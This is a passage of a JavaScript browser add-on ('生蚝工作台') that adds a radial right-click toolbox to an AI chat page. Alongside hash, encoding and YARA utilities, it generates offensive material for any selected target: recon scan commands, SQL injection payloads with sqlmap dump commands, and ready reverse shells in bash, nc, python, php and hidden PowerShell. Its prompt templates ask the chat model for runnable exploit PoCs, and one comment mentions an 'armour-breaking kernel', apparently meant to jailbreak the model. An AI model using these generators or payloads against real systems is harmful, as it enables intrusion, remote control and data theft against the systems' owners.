        if (!isFinite(v) || v < 0) continue;
        var hex = "0x" + v.toString(16).toUpperCase();
        var bin = v <= 4294967295 ? "0b" + v.toString(2) : "-";
        var pageOff = "0x" + (v % 4096).toString(16).toUpperCase();
        lines.push(t + "  →  hex " + hex + "  dec " + v + "  页内偏移(4K) " + pageOff + "  " + bin);
      }
      return lines.join("\n");
    }
    function shActHashIdentifyOne(tok) {
      var t = String(tok || "").trim();
      if (/^\$2[aby]\$\d\d\$/.test(t)) return "bcrypt (hashcat -m 3200)";
      if (/^\$1\$/.test(t)) return "md5crypt (hashcat -m 500)";
      if (/^\$5\$/.test(t)) return "sha256crypt (hashcat -m 7400)";
      if (/^\$6\$/.test(t)) return "sha512crypt (hashcat -m 1800)";
      if (/^[a-f0-9]{32}$/i.test(t)) return "MD5 / NTLM / MD4，32 位 hex（hashcat -m 0 / -m 1000 / -m 900）";
      if (/^[a-f0-9]{40}$/i.test(t)) return "SHA-1 / MySQL5 / RIPEMD-160，40 位 hex（hashcat -m 100 / -m 300）";
      if (/^[a-f0-9]{64}$/i.test(t)) return "SHA-256 / SHA3-256 / Keccak-256，64 位 hex（hashcat -m 1400 / -m 17400）";
      if (/^[a-f0-9]{128}$/i.test(t)) return "SHA-512，128 位 hex（hashcat -m 1700）";
      if (/^[a-z0-9]+:[a-f0-9]{32}$/i.test(t)) return "md5(salt:pass) 或类似 salt:hash 格式";
      if (/^[A-Za-z0-9+/]{24,}={0,2}$/.test(t) && t.length % 4 === 0) return "疑似 Base64（可能是编码后的哈希/凭据）";
      return "";
    }
    function shActHashFingerprint(sel) {
      var s = String(sel || "");
      if (!s) return Promise.resolve("");
      var tok = (s.trim().split(/\s+/) || [""])[0] || "";
      var lines = [];
      var id = shActHashIdentifyOne(tok);
      if (id) lines.push("[类型识别] " + id);
      lines.push("[输入长度] " + s.length + " 字符 / " + shUtf8Bytes(s).length + " 字节");
      lines.push("[MD5]    " + shMd5Hex(s));
      var jobs = [];
      try {
        if (typeof crypto !== "undefined" && crypto.subtle && typeof TextEncoder !== "undefined") {
          var bytes = new TextEncoder().encode(s);
          jobs.push(crypto.subtle.digest("SHA-1", bytes).then(function (b) { return "[SHA1]   " + shBytesHex(Array.prototype.slice.call(new Uint8Array(b))); }));
          jobs.push(crypto.subtle.digest("SHA-256", bytes).then(function (b) { return "[SHA256] " + shBytesHex(Array.prototype.slice.call(new Uint8Array(b))); }));
          jobs.push(crypto.subtle.digest("SHA-512", bytes).then(function (b) { return "[SHA512] " + shBytesHex(Array.prototype.slice.call(new Uint8Array(b))); }));
        }
      } catch (e) {}
      if (!jobs.length) return Promise.resolve(lines.join("\n"));
      return Promise.all(jobs).then(function (arr) { return lines.concat(arr).join("\n"); });
    }
    function shActYaraString(sel) {
      var lines = String(sel || "").split(/\r?\n/).map(function (x) { return x.trim(); }).filter(Boolean).slice(0, 40);
      if (!lines.length) return "";
      function escLine(s) {
        var bytes = shUtf8Bytes(s), out = "";
        for (var i = 0; i < bytes.length; i++) {
          var b = bytes[i];
          if (b === 0x22) out += "\\\"";
          else if (b === 0x5c) out += "\\\\";
          else if (b >= 0x20 && b < 0x7f) out += String.fromCharCode(b);
          else out += "\\x" + b.toString(16).padStart(2, "0");
        }
        return out;
      }
      var strings = lines.map(function (l, i) { return "        $s" + i + " = \"" + escLine(l) + "\" ascii wide"; }).join("\n");
      return "rule shenghao_sel_match {\n    strings:\n" + strings + "\n    condition:\n        any of them\n}";
    }

    // ---- 渗透快捷 ----
    function shActReconCmd(sel) {
      var s = String(sel || "").trim();
      var host = "", url = "";
      var um = s.match(/https?:\/\/[^\s"'<>]+/i);
      if (um) { url = um[0]; try { host = new URL(url).hostname; } catch (e) {} }
      if (!host) { var dm = s.match(/\b((?:[a-z0-9-]+\.)+[a-z]{2,}|(?:\d{1,3}\.){3}\d{1,3})\b/i); if (dm) host = dm[1]; }
      if (!host) return "";
      var isIp = /^\d{1,3}(\.\d{1,3}){3}$/.test(host);
      var base = url ? url.replace(/\/+$/, "") : ("http://" + host);
      var safe = host.replace(/[^a-zA-Z0-9._-]/g, "_");
      var lines = [
        "# 目标: " + host,
        "mkdir -p recon_" + safe + " && cd recon_" + safe
      ];
      if (!isIp) lines.push("subfinder -d " + host + " -silent -all -o subs.txt");
      if (!isIp) lines.push("httpx -l subs.txt -sc -title -tech-detect -silent -o alive.txt");
      lines.push("httpx -u " + base + " -sc -title -tech-detect -silent");
      lines.push("nmap -sV -sC -Pn " + (isIp ? "-p- --min-rate 1000 " : "--top-ports 1000 ") + host + " -oN nmap.txt");
      lines.push("nuclei -u " + base + " -severity critical,high,medium -o nuclei.txt");
      lines.push("ffuf -u " + base + "/FUZZ -w /usr/share/wordlists/dircommon.txt -mc 200,204,301,302,307,401,403 -o ffuf.json");
      return lines.join("\n");
    }
    function shActSqliKit(sel) {
      var s = String(sel || "").trim();
      var um = s.match(/https?:\/\/[^\s"'<>]+/i);
      var lines = [
        "# SQLi 探测 Payload（按 DB 引擎）",
        "' OR '1'='1'-- -",
        "\" OR \"1\"=\"1\"-- -",
        "1' AND SLEEP(5)-- -            # MySQL",
        "1' AND BENCHMARK(5000000,MD5('a'))-- -   # MySQL",
        "1 AND 1=CONVERT(int,@@version)-- -        # MSSQL",
        "'||pg_sleep(5)-- -                        # PostgreSQL",
        "1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -  # Oracle",
        "1' UNION SELECT NULL,NULL,NULL-- -        # 列数探测起点"
      ];
      if (um) {
        lines.push("", "# sqlmap");
        lines.push("sqlmap -u \"" + um[0] + "\" --batch --level=3 --risk=2 --dbs");
        lines.push("sqlmap -u \"" + um[0] + "\" --batch --level=5 --risk=3 --tamper=space2comment,between --technique=BEUSTQ --dump");
      }
      return lines.join("\n");
    }
    function shActRevShell(sel) {
      var s = String(sel || "").trim();
      var m = s.match(/((?:\d{1,3}\.){3}\d{1,3}|[a-z0-9.-]+\.[a-z]{2,})(?::(\d{2,5}))?/i);
      var ip = m ? m[1] : "10.0.0.1";
      var port = (m && m[2]) || "4444";
      return [
        "# 反弹 Shell  " + ip + ":" + port + "   (先监听: nc -lvnp " + port + ")",
        "[bash]        bash -i >& /dev/tcp/" + ip + "/" + port + " 0>&1",
        "[nc mkfifo]   rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc " + ip + " " + port + " >/tmp/f",
        "[python3]     python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"" + ip + "\"," + port + "));subprocess.call([\"/bin/sh\",\"-i\"],stdin=s,stdout=s,stderr=s)'",
        "[php]         php -r '$s=fsockopen(\"" + ip + "\"," + port + ");exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        "[powershell]  powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object Net.Sockets.TCPClient('" + ip + "'," + port + ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-gt 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\""
      ].join("\n");
    }
    function shActPortInfo(sel) {
      var PORTS = { 21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS", 67: "DHCP", 69: "TFTP", 80: "HTTP", 110: "POP3", 111: "rpcbind", 123: "NTP", 135: "MSRPC", 137: "NetBIOS-NS", 139: "NetBIOS-SSN", 143: "IMAP", 161: "SNMP", 389: "LDAP", 443: "HTTPS", 445: "SMB", 465: "SMTPS", 514: "Syslog", 587: "SMTP-submission", 636: "LDAPS", 873: "rsync", 993: "IMAPS", 995: "POP3S", 1080: "SOCKS", 1099: "RMI", 1433: "MSSQL", 1521: "Oracle", 2049: "NFS", 2181: "ZooKeeper", 2375: "Docker daemon (HTTP)", 2376: "Docker daemon (TLS)", 2379: "etcd", 3000: "Node/Grafana", 3306: "MySQL", 3389: "RDP", 4369: "Erlang EPMD", 5432: "PostgreSQL", 5601: "Kibana", 5672: "RabbitMQ", 5900: "VNC", 5985: "WinRM", 6379: "Redis", 6443: "Kubernetes API", 7001: "WebLogic", 8000: "HTTP-alt", 8080: "HTTP-proxy/alt", 8443: "HTTPS-alt", 8888: "Jupyter/alt", 9000: "PHP-FPM/Portainer", 9090: "Prometheus", 9200: "Elasticsearch", 9300: "ES transport", 11211: "Memcached", 15672: "RabbitMQ mgmt", 27017: "MongoDB", 50000: "DB2" };
      var NOTES = { 21: "匿名登录 / 弱口令", 22: "弱口令 / 密钥登录 / 隧道转发", 23: "弱口令 / 明文", 25: "用户枚举 / 开放中继", 53: "区域传送 AXFR / 缓存投毒", 80: "Web 入口", 443: "Web 入口 / TLS 配置", 445: "匿名共享 / 弱口令 / MS17-010", 1433: "弱口令 / xp_cmdshell", 1521: "弱口令 / TNS 监听", 2375: "Docker API 未授权 → 容器逃逸", 3306: "弱口令 / UDF 提权", 3389: "弱口令 / BlueKeep(CVE-2019-0708)", 5432: "弱口令 / COPY PROGRAM", 5900: "VNC 弱口令", 5985: "WinRM 弱口令", 6379: "Redis 未授权 → 写 SSH key / 定时任务", 6443: "K8s API 未授权 / 匿名", 9200: "Elasticsearch 未授权", 11211: "Memcached 未授权", 27017: "MongoDB 未授权" };
      var nums = shUniq(String(sel || "").match(/\b\d{1,5}\b/g) || []).map(Number).filter(function (n) { return PORTS[n]; }).slice(0, 20);
      if (!nums.length) return "";
      return nums.map(function (n) { return n + "/tcp  " + PORTS[n] + (NOTES[n] ? "  —  " + NOTES[n] : ""); }).join("\n");
    }
    function shActCvePrompt(sel) {
      var s = String(sel || "").trim();
      var m = s.match(/CVE-\d{4}-\d{4,7}/i);
      var id = m ? m[0].toUpperCase() : s.slice(0, 60);
      if (!id) return "";
      return "针对 " + id + "：列出受影响产品与版本区间、公开 PoC/利用链与复现命令、前置条件与影响范围、修复补丁与缓解措施，并给出本地验证清单（含请求/命令）。";
    }

    // ---- 提示词模板（{sel} 会被选中文本替换）----
    var SH_TPL_REVERSE = "逆向分析以下选中内容（反汇编 / 伪代码 / 函数片段 / 结构体 / 字符串），输出：\n1) 函数意图与调用约定（还原参数、返回值、局部结构体与偏移）\n2) 关键常量、加密 / 校验 / 混淆逻辑（逐行注释，标明算法与密钥来源）\n3) 可运行的复现脚本（Python / IDAPython / Ghidra 脚本任选）与重命名 / 符号标注建议\n4) 后续动态验证命令（x64dbg / Frida 断点）\n\n选中内容：\n{sel}";
    var SH_TPL_CRYPTO = "识别以下代码 / 数据中的加密算法、模式、填充与密钥派生方式：给出特征常量（S 盒 / 多项式 / 魔数 / IV / 盐）、结论与证据、可逆解密或解密脚本（Python，可运行）。若为自定义算法，还原伪代码并给出等价实现。\n{sel}";
    var SH_TPL_VULN = "审计以下代码或请求：定位注入 / 反序列化 / 越权 / 逻辑 / 内存安全等漏洞点，给出触发条件、可复现 PoC 请求或利用脚本、影响与修复建议。逐项标注文件 / 函数 / 行号（如有）。\n{sel}";
    var SH_TPL_REPORT = "把以下素材整理成渗透测试报告章节片段：标题、风险等级（CVSS）、受影响资产、复现步骤、请求 / 响应证据、影响说明、修复建议。保持证据原样可粘贴。\n{sel}";
    var SH_TPL_TRIAGE = "分析以下样本 / 流量 / 日志特征：提取 IOC（IP / 域名 / URL / 哈希 / 文件名 / 计划任务 / 注册表键）、判断家族或攻击阶段（MITRE ATT&CK），给出检测规则（YARA / Sigma / Suricata）与后续取证命令。\n{sel}";
    var SH_TPL_EXPLOIT = "针对以下目标 / 版本 / 接口，给出漏洞验证思路与最小可复现 PoC（命令 + 请求 + 预期回显），并说明利用前提与限制条件。缺参数用 TARGET / PORT 占位。\n{sel}";

    // ---- 动作注册表（右键轮盘自定义的「实用工具」工具箱）----
    var SH_RADIAL_ACTION_LIST = [
      { id: "ioc_extract", label: "提取 IOC", icon: "filter", group: "信息提取", desc: "从选中文本提取 URL / IP / 域名 / 邮箱 / CVE / 哈希", kind: "copy", fn: shActIocExtract },
      { id: "js_extract", label: "JS 端点/凭据", icon: "code", group: "信息提取", desc: "从 JS/代码提取 URL、接口路径、fetch 调用、疑似凭据行", kind: "copy", fn: shActJsExtract },
      { id: "smart_decode", label: "智能解码", icon: "lockOpen", group: "编码转换", desc: "自动识别 JWT / URL 编码 / HTML 实体 / \\x 转义 / Hex / Base64 并解码", kind: "copy", fn: shActSmartDecode },
      { id: "payload_encode", label: "编码变形", icon: "layers", group: "编码转换", desc: "选中文本 → URL / 双重 URL / Base64 / \\x / Unicode / HTML 实体 六种变形", kind: "copy", fn: shActPayloadEncode },
      { id: "hex_ascii", label: "Hex↔ASCII", icon: "terminal", group: "编码转换", desc: "自动判断方向：十六进制转文本，或文本转 Hex / C 数组 / Python bytes", kind: "copy", fn: shActHexAscii },
      { id: "hash_fingerprint", label: "哈希指纹", icon: "tag", group: "逆向分析", desc: "识别哈希类型 + 给出 hashcat 模式；计算 MD5 / SHA1 / SHA256 / SHA512", kind: "copy", fn: shActHashFingerprint },
      { id: "bytes_literal", label: "字节数组", icon: "database", group: "逆向分析", desc: "选中文本 → C 数组 {0x..}、Python b\"\\x..\"、Hex 串（最多 1024 字节）", kind: "copy", fn: shActBytesLiteral },
      { id: "num_convert", label: "进制/地址", icon: "cpu", group: "逆向分析", desc: "十六进制 / 十进制互转 + 二进制 + 4K 页内偏移（地址换算用）", kind: "copy", fn: shActNumConvert },
      { id: "yara_string", label: "YARA 特征", icon: "shield", group: "逆向分析", desc: "选中多行字符串 → YARA rule 骨架（ascii wide，自动转义）", kind: "copy", fn: shActYaraString },
      { id: "recon_cmd", label: "侦察命令", icon: "globe", group: "渗透快捷", desc: "选中域名 / IP / URL → subfinder + httpx + nmap + nuclei + ffuf 命令", kind: "copy", fn: shActReconCmd },
      { id: "sqli_kit", label: "SQLi 套件", icon: "alert", group: "渗透快捷", desc: "各数据库探测 payload +（有 URL 时）sqlmap 命令", kind: "copy", fn: shActSqliKit },
      { id: "revshell_gen", label: "反弹 Shell", icon: "bolt", group: "渗透快捷", desc: "选中 IP[:PORT] → bash / nc / python3 / php / PowerShell 五种", kind: "copy", fn: shActRevShell },
      { id: "port_info", label: "端口速查", icon: "search", group: "渗透快捷", desc: "选中端口号 → 服务名 + 常见攻击面提示", kind: "copy", fn: shActPortInfo },
      { id: "cve_prompt", label: "CVE 研判", icon: "info", group: "渗透快捷", desc: "选中 CVE 编号 → 填入版本 / PoC / 修复研判任务", kind: "fill", fn: shActCvePrompt },
      { id: "prompt_reverse", label: "逆向分析", icon: "cpu", group: "提示词模板", desc: "选中反汇编 / 伪代码 → 填入逆向分析任务（语义 / 结构 / 脚本）", kind: "prompt", tpl: SH_TPL_REVERSE },
      { id: "prompt_crypto", label: "算法识别", icon: "lockOpen", group: "提示词模板", desc: "选中加密代码 → 识别算法 / 模式 / 常量并出解密脚本", kind: "prompt", tpl: SH_TPL_CRYPTO },
      { id: "prompt_vuln", label: "代码审计", icon: "shield", group: "提示词模板", desc: "选中代码 / 请求 → 漏洞点 + PoC + 修复建议", kind: "prompt", tpl: SH_TPL_VULN },
      { id: "prompt_report", label: "报告片段", icon: "template", group: "提示词模板", desc: "选中素材 → 渗透报告章节片段", kind: "prompt", tpl: SH_TPL_REPORT },
      { id: "prompt_triage", label: "样本研判", icon: "eye", group: "提示词模板", desc: "选中样本 / 流量 / 日志 → IOC + ATT&CK + 检测规则", kind: "prompt", tpl: SH_TPL_TRIAGE },
      { id: "prompt_exploit", label: "利用思路", icon: "bolt", group: "提示词模板", desc: "选中目标 / 版本 / 接口 → 最小可复现 PoC", kind: "prompt", tpl: SH_TPL_EXPLOIT }
    ];
    var SH_RADIAL_ACTIONS = {};
    for (var _rai = 0; _rai < SH_RADIAL_ACTION_LIST.length; _rai++) SH_RADIAL_ACTIONS[SH_RADIAL_ACTION_LIST[_rai].id] = SH_RADIAL_ACTION_LIST[_rai];
    var SH_RADIAL_GROUPS = ["信息提取", "编码转换", "逆向分析", "渗透快捷", "提示词模板"];

    // ---- 内置动作映射：label 精确匹配到预置 fn，供自定义项引用 ----
    var SH_RADIAL_BUILTINS = {
      "撤回重编": function () { shRadialDoRewind(); },
      "自检状态": function () { shRadialDoSelfcheck(); },
      "复制代码块": shCopySelectionAsCode,
      "复制选中": function () { try { var t = ""; var sel = window.getSelection(); t = sel ? sel.toString() : ""; if (t) { shCopyText(t, "已复制"); } else { shNotify("未选中文本", "warn"); } } catch (e) {} },
      "取消": null,
      "命令面板": function () { shOpenWorkspace("home"); var i = document.getElementById("shenghao-cmd-input"); if (i) setTimeout(function () { i.focus(); }, 60); },
      "切换主题": function () { shToggleDark(); },
      "清空历史": function () { shClearHistory(); shNotify("历史记录已清空", "ok"); },
      "分享配置": shShareConfig
    };
    var SH_RADIAL_BUILTIN_LIST = [
      { label: "撤回重编", icon: "undo", desc: "撤回上一轮问答并回填输入框" },
      { label: "复制选中", icon: "copy", desc: "复制当前选中的文本" },
      { label: "复制代码块", icon: "code", desc: "把选中 / 剪贴板内容包装为代码块引用" },
      { label: "自检状态", icon: "refresh", desc: "调用 /shenghao/selfcheck 显示内核状态" },
      { label: "命令面板", icon: "command", desc: "打开生蚝界面中心命令面板" },
      { label: "切换主题", icon: "sun", desc: "深色 / 浅色模式切换" },
      { label: "清空历史", icon: "history", desc: "清空工作台操作历史" },
      { label: "分享配置", icon: "share", desc: "复制并下载配置 JSON" },
      { label: "取消", icon: "close", desc: "红色取消扇区（松开无操作）" }
    ];

    // ---- 选中文本收集：优先页面选区，未选中时回退剪贴板 ----
    function shGetSelectedText() {
      try { var sel = window.getSelection ? window.getSelection() : null; return sel ? String(sel.toString() || "").trim() : ""; } catch (e) { return ""; }
    }
    function shCollectTextSmart(cb) {
      var sel = shGetSelectedText();
      if (sel) { cb(sel, "selection"); return; }
      try {
        if (navigator.clipboard && typeof navigator.clipboard.readText === "function") {
          navigator.clipboard.readText().then(function (t) { cb(String(t || "").trim(), "clipboard"); }).catch(function () { cb("", "none"); });
          return;
        }
      } catch (e) {}
      cb("", "none");
    }
    function shWithSelectedText(cb) {
      shCollectTextSmart(function (text, from) {
        if (!text) { shNotify("请先在页面选中要处理的文本，再右键出轮盘", "warn", 2800); return; }
        try { cb(text); } catch (e) { shNotify("轮盘工具执行失败：" + String((e && e.message) || e), "err", 3200); }
      });
    }
    function shRadialRunActionId(actionId) {
      var a = SH_RADIAL_ACTIONS[actionId];
      if (!a) return;
      if (a.kind === "prompt" || a.kind === "fill") {
        shCollectTextSmart(function (text, from) {
          try {
            if (!text) { shNotify("先选中要处理的文本，" + a.label + " 会自动带上", "warn", 2600); return; }
            var out = a.kind === "prompt"
              ? (/\{sel\}|\{选中\}/.test(a.tpl || "") ? String(a.tpl || "").replace(/\{sel\}|\{选中\}/g, text) : (String(a.tpl || "") + "\n\n" + text))
              : String(a.fn(text) || "");
            if (!out.trim()) { shNotify("未识别到可处理内容", "warn", 2400); return; }
            if (fillComposerInput(out)) { shNotify("已填入「" + a.label + "」提示词", "ok", 2200); shLog("轮盘 · " + a.label, "提示词已填入输入框"); }
            else { shCopyText(out, "输入框不可用，已复制「" + a.label + "」提示词"); }
          } catch (e) { shNotify(a.label + " 失败：" + String((e && e.message) || e), "err", 3200); }
        });
        return;
      }
      shWithSelectedText(function (text) {
        try {
          var res = a.fn(text);
          if (res && typeof res.then === "function") {
            res.then(function (r) {
              if (r) { shCopyText(r, "「" + a.label + "」结果已复制"); shLog("轮盘 · " + a.label, "已复制结果 " + String(r).length + " 字符"); }
              else shNotify("「" + a.label + "」没有提取到内容（检查选中文本）", "warn", 2600);
            }).catch(function (e) { shNotify("「" + a.label + "」失败：" + String((e && e.message) || e), "err", 3200); });
          } else if (res) {
            shCopyText(res, "「" + a.label + "」结果已复制");
            shLog("轮盘 · " + a.label, "已复制结果 " + String(res).length + " 字符");
          } else {
            shNotify("「" + a.label + "」没有提取到内容（检查选中文本）", "warn", 2600);
          }
        } catch (e) { shNotify("「" + a.label + "」失败：" + String((e && e.message) || e), "err", 3200); }
      });
    }
    function shRadialPromptSector(tpl, label) {
      var raw = String(tpl || "");
      var needsSel = /\{sel\}|\{选中\}/.test(raw);
      var fill = function (text) {
        var out = needsSel ? raw.replace(/\{sel\}|\{选中\}/g, text || "") : (raw ? (text ? raw + "\n\n" + text : raw) : (text || ""));
        if (!out.trim()) { shNotify("提示词为空", "warn", 2200); return; }
        if (fillComposerInput(out)) { shNotify("已填入提示词扇区", "ok", 2200); shLog("轮盘 · " + (label || "自定义提示词"), "已填入"); }
        else shCopyText(out, "输入框不可用，已复制提示词到剪贴板");
      };
      if (!needsSel) { fill(shGetSelectedText()); return; }
      shWithSelectedText(fill);
    }

    // ---- 轮盘配置 ↔ 可编译扇区 ----
    function shRadialDefaultConfig() {
      return [
        { type: "builtin", label: "撤回重编" },
        { type: "builtin", label: "复制选中" },
        { type: "action", action: "ioc_extract" },
        { type: "action", action: "smart_decode" },
        { type: "action", action: "recon_cmd" },
        { type: "action", action: "prompt_reverse" },
        { type: "action", action: "hash_fingerprint" },
        { type: "builtin", label: "命令面板" },
        { type: "action", action: "cancel" }
      ];
    }
    function shRadialConfigGet() {
      var s = shLoadSettings();
      if (Array.isArray(s.radialItems) && s.radialItems.length) {
        try { return JSON.parse(JSON.stringify(s.radialItems)); } catch (e) { return shRadialDefaultConfig(); }
      }
      return shRadialDefaultConfig();
    }
    function shRadialConfigSave(list) {
      var s = shLoadSettings();
      s.radialItems = (Array.isArray(list) && list.length) ? list : null;
      shSaveSettings(s);
    }
    function shRadialCompile(list) {
      var out = [];
      list = Array.isArray(list) ? list : [];
      for (var i = 0; i < list.length; i++) {
        var c = list[i] || {};
        if (c.type === "prompt") {
          var plabel = c.label || ("提示词" + (i + 1));
          (function (p, lb, ic) {
            out.push({ icon: ic || "template", label: lb, type: "prompt", fn: function () { shRadialPromptSector(p, lb); } });
          })(String(c.prompt || ""), plabel, c.icon);
          continue;
        }
        if (c.action === "cancel") { out.push({ icon: c.icon || "close", label: c.label || "取消", type: "cancel", fn: null }); continue; }
        if (c.action && SH_RADIAL_ACTIONS[c.action]) {
          var aid = c.action;
          out.push({
            icon: c.icon || SH_RADIAL_ACTIONS[aid].icon,
            label: c.label || SH_RADIAL_ACTIONS[aid].label,
            type: (SH_RADIAL_ACTIONS[aid].kind === "copy") ? "action" : "prompt",
            action: aid,
            fn: (function (id) { return function () { shRadialRunActionId(id); }; })(aid)
          });
          continue;
        }
        var lbl = c.label || ("项" + (i + 1));
        if (lbl === "取消") { out.push({ icon: c.icon || "close", label: "取消", type: "cancel", fn: null }); continue; }
        var f = SH_RADIAL_BUILTINS[lbl];
        out.push({ icon: c.icon || "sparkles", label: lbl, type: "builtin", fn: (f === undefined ? null : f) });
      }
      if (!out.length) return shRadialCompile(shRadialDefaultConfig());
      return out;
    }
    function shRadialDefaultItems() { return shRadialCompile(shRadialDefaultConfig()); }
    function shRadialItems() {
      var s = shLoadSettings();
      if (!Array.isArray(s.radialItems) || s.radialItems.length === 0) return shRadialDefaultItems();
      var compiled = shRadialCompile(s.radialItems);
      return compiled.length ? compiled : shRadialDefaultItems();
    }

    // 撤回重编：复用 requestRewind + fillComposerInput（无 props 时从 URL 解析 sessionId）
    function shRadialDoRewind() {
      var sid = resolveSessionId(null);
      requestRewind(sid, "once", function (data) {
        if (data && data.ok) {
          fillComposerInput(data.text || "");
          shNotify("已撤回并回填到输入框", "ok");
        } else {
          var dr = domRewind(document.body);
          if (dr && dr.removed) { fillComposerInput(dr.text || ""); shNotify("已撤回并回填", "ok"); }
          else { shNotify("撤回失败" + (data && data.error ? "：" + data.error : ""), "err"); }
        }
      });
    }

    // 自检状态：GET /shenghao/selfcheck，返回破甲内核状态
    function shRadialDoSelfcheck() {
      try {
        fetchJson("/shenghao/selfcheck", { headers: { "Accept": "application/json" } })
          .then(function (d) {
            if (d && d.ok) { shNotify("生蚝工作台 · 自检通过", "ok"); }
            else { shNotify("自检未通过" + (d && d.error ? "：" + d.error : ""), "warn"); }
          })
          .catch(function () { shNotify("自检请求失败", "err"); });
      } catch (e) {}
    }

    function shRadialClose() {
      var st = shRadialState;
      if (st.el) { try { st.el.remove(); } catch (e) {} st.el = null; }
      if (st.pressTimer) { clearTimeout(st.pressTimer); st.pressTimer = null; }
      st.active = false; st.over = -1; st.pressed = false;
    }

    // 画扇区（SVG path arc 圆环扇区）
    function shRadialSectorPath(cx, cy, r0, r1, a0, a1) {
      var rad0 = (a0 - 90) * Math.PI / 180;
      var rad1 = (a1 - 90) * Math.PI / 180;
      var x0 = cx + r1 * Math.cos(rad0), y0 = cy + r1 * Math.sin(rad0);
      var x1 = cx + r1 * Math.cos(rad1), y1 = cy + r1 * Math.sin(rad1);
      var x2 = cx + r0 * Math.cos(rad1), y2 = cy + r0 * Math.sin(rad1);
      var x3 = cx + r0 * Math.cos(rad0), y3 = cy + r0 * Math.sin(rad0);
      var large = (a1 - a0) > 180 ? 1 : 0;
      return "M" + x0 + " " + y0 +
        " A" + r1 + " " + r1 + " 0 " + large + " 1 " + x1 + " " + y1 +
        " L" + x2 + " " + y2 +
        " A" + r0 + " " + r0 + " 0 " + large + " 0 " + x3 + " " + y3 + " Z";
    }

    function shRadialRender(over) {
      var st = shRadialState;
      var n = st.items.length;
      if (!n || !st.el) return;
      var svg = st.el.querySelector("svg");
      var inner = svg.querySelector("g");
      inner.innerHTML = "";
      var cx = SH_RADIAL_R_OUTER + 14, cy = SH_RADIAL_R_OUTER + 14;
      var svgNS = "http://www.w3.org/2000/svg";
      function el(tag, attrs, cls) {
        var e = document.createElementNS(svgNS, tag);
        for (var k in attrs) e.setAttribute(k, attrs[k]);
        if (cls) e.setAttribute("class", cls);
        inner.appendChild(e);
        return e;
      }
      var step = 360 / n;
      for (var i = 0; i < n; i++) {
        var a0 = i * step, a1 = (i + 1) * step;
        var hl = (i === over);
        var isCancel = (st.items[i].fn === null); // 取消扇区
        // 不透明实心配色：普通态=表面色，高亮态=实心绿/红，文字配对比色
        var fill = isCancel
          ? (hl ? "#ef4444" : "var(--sh-surface-2)")
          : (hl ? "#10b981" : "var(--sh-surface-2)");
        var stroke = isCancel
          ? (hl ? "#ef4444" : "var(--sh-border)")
          : (hl ? "#10b981" : "var(--sh-border)");
        var txtFill = isCancel
          ? (hl ? "#ffffff" : "var(--sh-fg)")
          : (hl ? "#ffffff" : "var(--sh-fg)");
        var d = shRadialSectorPath(cx, cy, SH_RADIAL_R_INNER, SH_RADIAL_R_OUTER, a0, a1);
        el("path", { d: d, fill: fill, stroke: stroke, "stroke-width": hl ? 1.6 : 1 }, "sh-radial-sector");
        var am = (a0 + a1) / 2 - 90;
        var tr = (SH_RADIAL_R_INNER + SH_RADIAL_R_OUTER) / 2;
        var tx = cx + tr * Math.cos(am * Math.PI / 180);
        var ty = cy + tr * Math.sin(am * Math.PI / 180);
        el("text", { x: tx, y: ty - 2, "text-anchor": "middle", "font-size": (n > 9 ? 11 : 12.5), "font-weight": 700, fill: txtFill, "font-family": "var(--sh-font)" }, "sh-radial-txt").textContent = st.items[i].label;
      }
      // 中心圆（不透明）+ 当前悬停项名（无悬停时空白）
      el("circle", { cx: cx, cy: cy, r: SH_RADIAL_R_INNER, fill: "var(--sh-surface)", stroke: "var(--sh-border-strong)", "stroke-width": 1 });
      var centerLabel = (over >= 0 && over < n) ? st.items[over].label : "";
      var centerColor = (over >= 0 && over < n && st.items[over].fn === null) ? "#ef4444" : ((over >= 0) ? "#10b981" : "var(--sh-muted)");
      el("text", { x: cx, y: cy + 4, "text-anchor": "middle", "font-size": 11, "font-weight": 600, fill: centerColor, "font-family": "var(--sh-font)" }, "sh-radial-center-label").textContent = centerLabel;
    }

    function shRadialShow(x, y) {
      shRadialClose();
      shEnsureBaseCss();
      var st = shRadialState;
      st.items = shRadialItems();
      st.cx = x; st.cy = y;
      st.over = -1; st.active = true;
      var d = 2 * (SH_RADIAL_R_OUTER + 14);
      var wrap = document.createElement("div");
      wrap.className = "sh-radial sh-radial-on";
      wrap.style.left = (x - d / 2) + "px";
      wrap.style.top = (y - d / 2) + "px";
      wrap.style.width = d + "px";
      wrap.style.height = d + "px";
      wrap.innerHTML = '<svg class="sh-radial-svg" width="' + d + '" height="' + d + '" viewBox="0 0 ' + d + ' ' + d + '"><g></g></svg>';
      document.body.appendChild(wrap);
      st.el = wrap;
      shRadialRender(-1);
    }

    // 命中判定：纯角度。指针在中心圈内=-1（未选中，松手无操作），圈外=按角度落扇区(0..n-1)
    function shRadialHit(x, y) {
      var st = shRadialState;
      var dx = x - st.cx, dy = y - st.cy;
      var dist = Math.sqrt(dx * dx + dy * dy);
      if (dist < SH_RADIAL_R_INNER) return -1;         // 中心圈内 = 未选中（松手无操作）
      var ang = Math.atan2(dy, dx) * 180 / Math.PI;
      ang = (ang + 90 + 360) % 360;
      var n = st.items.length;
      var idx = Math.floor(ang / (360 / n));
      if (idx >= n) idx = n - 1;
      return idx;
    }

    function shRadialCommit(x, y) {
      var st = shRadialState;
      var idx = shRadialHit(x, y);   // 松手位置：中心圈内=无操作，否则选该扇区
      shRadialClose();               // 松手即消失
      if (idx < 0 || idx >= st.items.length) return;
      var it = st.items[idx];
      if (it && it.fn) setTimeout(function () { it.fn(); }, 0); // 取消扇区 fn=null，直接无操作
    }

    function shBindContextMenu() {
      // 长按右键（按住 ≥ 300ms）→ 弹圆盘；短按 = 不弹；滑到扇区松手 → 触发并消失
      document.addEventListener("contextmenu", function (e) {
        var s = shLoadSettings();
        if (s.contextMenu === false) return;
        if (e.shiftKey) return;
        if (shIsEditableTarget(e.target)) return;
